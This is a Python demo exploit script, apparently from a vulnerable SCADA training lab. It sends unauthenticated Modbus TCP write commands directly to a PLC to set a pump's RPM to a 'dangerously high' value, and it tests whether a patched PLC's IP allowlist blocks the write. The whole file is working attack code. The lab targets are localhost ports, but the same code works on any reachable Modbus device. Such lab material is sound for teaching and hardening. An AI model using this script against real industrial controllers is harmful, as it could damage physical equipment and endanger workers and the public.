"""
Demo exploit for Vulnerability 1.6 (Modbus TCP half) - changing PLC
values directly, with no web login and no other vulnerability needed.

The point of this one: you never touch the SCADA web app at all. Plain
Modbus TCP has no authentication, so if you can reach the PLC's port on
the network, you can just... write to it. This script talks raw Modbus
TCP straight to the PLC, exactly like a real engineering workstation or
a `modpoll`/pymodbus-based tool would, except it has no business being
here.

Register map (see plc_modbus_server.py):
    0 = Pump RPM, 1 = pressure*10, 2 = power_kw, 3 = mode, 4 = fault_flag

Usage:
    # against the VULNERABLE PLC (default port 5020) - this will work,
    # the register changes and nothing stops it:
    python3 modbus_direct_write_attack.py

    # against the PATCHED PLC (port 5021) pretending to be the real SCADA
    # app (same host, 127.0.0.1 is allowlisted by default) - still works,
    # because it's a legitimate source:
    python3 modbus_direct_write_attack.py --port 5021

    # against the PATCHED PLC, but pretending to be a DIFFERENT host on
    # the network (not the SCADA app) - this is rejected:
    python3 modbus_direct_write_attack.py --port 5021 --bind-ip 127.0.0.2
"""
import argparse
import socket
import struct


def build_mbap(transaction_id: int, unit_id: int, pdu: bytes) -> bytes:
    length = len(pdu) + 1
    return struct.pack(">HHHB", transaction_id, 0, length, unit_id) + pdu


def read_register(sock, address, quantity=1):
    pdu = struct.pack(">BHH", 0x03, address, quantity)
    sock.sendall(build_mbap(1, 1, pdu))
    resp = sock.recv(256)
    func_code = resp[7]
    if func_code & 0x80:
        return None  # exception
    byte_count = resp[8]
    values = struct.unpack(f">{byte_count // 2}H", resp[9:9 + byte_count])
    return values


def write_register(sock, address, value):
    pdu = struct.pack(">BHH", 0x06, address, value)
    sock.sendall(build_mbap(2, 1, pdu))
    resp = sock.recv(256)
    func_code = resp[7]
    return func_code != 0x86  # True = accepted, False = rejected (exception response)


def run(host, port, bind_ip, dangerous_rpm):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if bind_ip:
        s.bind((bind_ip, 0))
        print(f"[*] Connecting as if from {bind_ip} (simulating a non-SCADA host on the network)")
    s.connect((host, port))

    print(f"[*] Connected directly to the PLC at {host}:{port} - no login, no web app involved at all.")

    before = read_register(s, 0)
    print(f"[*] Pump RPM before attack: {before[0] if before else 'unreadable'}")

    print(f"[*] Sending a direct Modbus WRITE to set RPM to {dangerous_rpm} (dangerously high)...")
    accepted = write_register(s, 0, dangerous_rpm)

    after = read_register(s, 0)
    print(f"[*] Pump RPM after attack:  {after[0] if after else 'unreadable'}")

    if accepted and after and after[0] == dangerous_rpm:
        print("\n[+] ATTACK SUCCEEDED - the PLC accepted an unauthenticated direct write.")
        print("    A real pump spinning at this RPM could trip, overheat, or fail outright.")
    else:
        print("\n[-] Attack blocked - this PLC rejected the write (patched / IP not allowlisted).")

    s.close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Direct Modbus TCP write attack (bypasses the SCADA web app entirely)")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=5020, help="5020 = vulnerable PLC, 5021 = patched PLC")
    parser.add_argument("--bind-ip", default=None, help="Source IP to connect from, e.g. 127.0.0.2 to simulate a different host")
    parser.add_argument("--rpm", type=int, default=2999, help="Dangerous RPM value to inject")
    args = parser.parse_args()
    run(args.host, args.port, args.bind_ip, args.rpm)
